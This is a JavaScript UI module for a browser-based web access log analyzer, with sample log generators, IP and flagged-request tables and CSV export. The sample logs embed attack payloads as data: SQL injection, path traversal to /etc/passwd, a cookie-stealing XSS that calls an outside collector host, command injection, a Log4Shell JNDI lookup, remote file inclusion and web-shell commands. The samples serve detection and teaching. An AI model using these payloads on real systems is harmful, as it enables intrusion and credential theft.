import { analyzeLog } from "../lib/weblog.js";
import { $, copyButton, download, empty, findingsList, h, live, pill, pivotLinks } from "../ui.js";

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";
const ts = (min, sec) => `[20/Dec/2026:10:${String(min).padStart(2, "0")}:${String(sec).padStart(2, "0")} +0000]`;
const line = (ip, t, req, status, size, ua = UA, ref = "-") => `${ip} - - ${t} "${req}" ${status} ${size} "${ref}" "${ua}"`;

function attacksSample() {
  return [
    line("192.0.2.15", ts(0, 1), "GET / HTTP/1.1", 200, 5120),
    line("192.0.2.15", ts(0, 2), "GET /css/site.css HTTP/1.1", 200, 2210, UA, "https://shop.example.com/"),
    line("198.51.100.23", ts(1, 10), "GET /products.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20- HTTP/1.1", 200, 8812, "sqlmap/1.8.3#stable (https://sqlmap.example.org)"),
    line("198.51.100.23", ts(1, 11), "GET /products.php?id=1%20AND%20SLEEP(5) HTTP/1.1", 200, 512, "sqlmap/1.8.3#stable (https://sqlmap.example.org)"),
    line("198.51.100.23", ts(1, 12), "GET /download.php?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1", 200, 1830, "sqlmap/1.8.3#stable (https://sqlmap.example.org)"),
    line("203.0.113.61", ts(2, 0), "GET /search?q=%3Cscript%3Edocument.location%3D%27https%3A%2F%2Fcollect.example.net%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E HTTP/1.1", 200, 4410),
    line("203.0.113.61", ts(2, 5), "GET /ping.php?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd HTTP/1.1", 500, 0),
    line("203.0.113.62", ts(3, 0), "GET / HTTP/1.1", 400, 0, "${jndi:ldap://203.0.113.99:1389/Exploit}"),
    line("203.0.113.62", ts(3, 1), "GET /.env HTTP/1.1", 200, 612, "python-requests/2.32.3"),
    line("203.0.113.62", ts(3, 2), "GET /.git/config HTTP/1.1", 404, 0, "python-requests/2.32.3"),
    line("203.0.113.62", ts(3, 3), "GET /page.php?url=http://198.51.100.200/shell.txt HTTP/1.1", 200, 220, "python-requests/2.32.3"),
    line("192.0.2.15", ts(4, 0), "GET /cart HTTP/1.1", 200, 3100),
  ].join("\n");
}

function bruteSample() {
  const out = [];
  for (let i = 0; i < 30; i++) out.push(line("203.0.113.88", ts(5, i * 2), "POST /wp-login.php HTTP/1.1", i === 29 ? 302 : 200, 4200, "Mozilla/5.0 (X11; Linux x86_64)"));
  const words = ["admin", "backup", "old", "test", "dev", "api", "private", "uploads", "config", "db", "logs", "tmp", "staging", "cgi-bin/", "server-status", "phpmyadmin", "wp-config.php.bak", "site-backup.zip", "dump.sql", "console", "manager/html", "actuator/env"];
  words.forEach((w, i) => out.push(line("198.51.100.140", ts(7, i), `GET /${w} HTTP/1.1`, i === 4 ? 200 : 404, i === 4 ? 1200 : 153, "gobuster/3.6")));
  for (let i = 0; i < 70; i++) out.push(line("192.0.2.77", ts(8, Math.floor(i * 0.8)), `GET /api/items?page=${i} HTTP/1.1`, i > 55 ? 503 : 200, 900, "Go-http-client/1.1"));
  out.push(line("192.0.2.15", ts(9, 0), "GET / HTTP/1.1", 200, 5120));
  return out.join("\n");
}

function iisSample() {
  const ua = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)";
  return [
    "#Software: Microsoft Internet Information Services 10.0",
    "#Version: 1.0",
    "#Date: 2026-12-20 10:00:00",
    "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken",
    `2026-12-20 10:00:05 10.0.4.20 GET /owa/ - 443 - 192.0.2.40 ${ua} - 200 0 0 31`,
    `2026-12-20 10:12:40 10.0.4.20 POST /aspnet_client/upload.aspx - 443 - 203.0.113.140 ${ua} - 200 0 0 120`,
    `2026-12-20 10:13:02 10.0.4.20 GET /aspnet_client/cmd.aspx - 443 - 203.0.113.140 ${ua} - 200 0 0 15`,
    `2026-12-20 10:13:10 10.0.4.20 POST /aspnet_client/cmd.aspx - 443 - 203.0.113.140 ${ua} - 200 0 0 402`,
    `2026-12-20 10:13:30 10.0.4.20 GET /aspnet_client/cmd.aspx c=whoami%26%26ipconfig 443 - 203.0.113.140 ${ua} - 200 0 0 380`,
    `2026-12-20 10:14:00 10.0.4.20 GET /default.aspx id=1%27+or+%271%27%3D%271 443 - 198.51.100.9 curl/8.5.0 - 500 0 0 12`,
  ].join("\n");
}

const SAMPLES = { attacks: attacksSample, brute: bruteSample, iis: iisSample };
const MAX_ROWS = 300;

function attackLink(id) {
  if (!id) return "–";
  const root = document.body.dataset.root ?? "./";
  return h("a", { href: `${root}tools/mitre-attack-lookup/#${id}` }, id);
}

function summaryText(r) {
  const parts = [`${r.total} line${r.total === 1 ? "" : "s"}`, `${r.parsed} parsed`, `${r.ips.length} source IP${r.ips.length === 1 ? "" : "s"}`, `${r.flagged.length} flagged request${r.flagged.length === 1 ? "" : "s"}`];
  if (r.truncated) parts.push("input truncated at 50,000 lines");
  return parts.join(" · ");
}

function reportText(r) {
  const lines = [`Web log analysis: ${summaryText(r)}`, "", "Findings:"];
  for (const f of r.findings) lines.push(`  [${f.severity}] ${f.title}${f.attack ? ` (${f.attack})` : ""}`);
  lines.push("", "Top source IPs:");
  for (const s of r.ips.slice(0, 15)) lines.push(`  ${s.ip}  requests=${s.requests} attacks=${s.attacks} errors=${s.errors} peak/min=${s.peakPerMinute.count}${s.types.length ? `  ${s.types.join("; ")}` : ""}`);
  return lines.join("\n");
}

function csv(r) {
  const q = (v) => `"${String(v ?? "").replace(/"/g, '""')}"`;
  return ["line,ip,time,method,path,status,user_agent,hits"]
    .concat(r.flagged.map((e) => [e.n, e.ip, e.time, e.method, e.path, e.status, e.ua, e.hits.map((x) => x.label).join("; ")].map(q).join(",")))
    .join("\n");
}

function ipTable(r) {
  const rows = r.ips.slice(0, 50);
  return h(
    "div.panel",
    {},
    h("h2", {}, "Top source IPs"),
    h(
      "div.table-wrap",
      {},
      h(
        "table.data",
        {},
        h("thead", {}, h("tr", {}, ["IP", "Requests", "Attack requests", "4xx/5xx", "Peak / min", "First → last", "What it did"].map((t) => h("th", {}, t)))),
        h(
          "tbody",
          {},
          rows.map((s) =>
            h(
              "tr",
              {},
              h("td.mono", {}, s.ip, " ", pivotLinks(s.ip, "ip")),
              h("td", {}, String(s.requests)),
              h("td", {}, s.attacks ? pill(s.attacks >= 5 ? "high" : "medium", String(s.attacks)) : "0"),
              h("td", {}, String(s.errors)),
              h("td", {}, String(s.peakPerMinute.count || "–")),
              h("td.mono", {}, s.first ? `${s.first} → ${s.last}` : "–"),
              h("td", {}, s.types.length ? s.types.join(", ") : "–"),
            ),
          ),
        ),
      ),
    ),
    r.ips.length > rows.length ? h("p.hint", {}, `Showing the top ${rows.length} of ${r.ips.length} IPs.`) : null,
  );
}

function statusPanel(r) {
  const codes = Object.keys(r.statusCounts).sort();
  const uas = r.userAgents.slice(0, 10);
  return h(
    "div.cols",
    {},
    h(
      "div.panel",
      {},
      h("h2", {}, "Status codes"),
      codes.length ? h("dl.kv", {}, codes.flatMap((c) => [h("dt", {}, c), h("dd", {}, String(r.statusCounts[c]))])) : empty("No status codes parsed."),
    ),
    h(
      "div.panel",
      {},
      h("h2", {}, "Top user agents"),
      uas.length ? h("dl.kv", {}, uas.flatMap((u) => [h("dt", {}, String(u.count)), h("dd", {}, u.ua)])) : empty("No user-agent column in this log format."),
    ),
  );
}

function flaggedTable(r) {
  if (!r.flagged.length) return h("div.panel", {}, h("h2", {}, "Flagged requests"), empty("No request matched an attack pattern."));
  const rows = r.flagged.slice(0, MAX_ROWS);
  return h(
    "div.panel",
    {},
    h("div.toolbar.top", {}, h("h2", {}, `Flagged requests (${r.flagged.length})`), h("span.spacer"), h("button.small.ghost", { type: "button", onclick: () => download("flagged-requests.csv", csv(r), "text/csv") }, "Download CSV")),
    h(
      "div.table-wrap",
      {},
      h(
        "table.data",
        {},
        h("thead", {}, h("tr", {}, ["Line", "IP", "Status", "Request (decoded)", "Why", "ATT&CK"].map((t) => h("th", {}, t)))),
        h(
          "tbody",
          {},
          rows.map((e) => {
            const sev = e.hits.some((x) => x.severity === "high") ? "high" : e.hits.some((x) => x.severity === "medium") ? "medium" : "low";
            const req = e.decoded.length > 220 ? `${e.decoded.slice(0, 220)}…` : e.decoded;
            return h(
              "tr",
              {},
              h("td", {}, String(e.n)),
              h("td.mono", {}, e.ip),
              h("td", {}, e.succeeded ? pill("high", String(e.status)) : String(e.status || "–")),
              h("td", {}, h("code.mono", {}, req)),
              h("td", {}, pill(sev), " ", e.hits.map((x) => x.label).join(", ")),
              h("td.mono", {}, [...new Set(e.hits.map((x) => x.attack).filter(Boolean))].flatMap((id, i) => (i ? [" ", attackLink(id)] : [attackLink(id)]))),
            );
          }),
        ),
      ),
    ),
    r.flagged.length > rows.length ? h("p.hint", {}, `Showing the first ${rows.length}; download the CSV for all ${r.flagged.length}.`) : null,
  );
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste access log lines above, or load a sample."));
    return;
  }
  const r = analyzeLog(raw);
  $("#results").replaceChildren(
    h("div.toolbar.top", {}, h("p.hint", {}, summaryText(r)), h("span.spacer"), copyButton(() => reportText(r), "Copy summary")),
    h("div.panel", {}, h("h2", {}, "Findings"), findingsList(r.findings)),
    ipTable(r),
    flaggedTable(r),
    statusPanel(r),
  );
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample]();
    render();
  }),
);
$("#clear").addEventListener("click", () => {
  $("#input").value = "";
  render();
});
live([$("#input")], render);
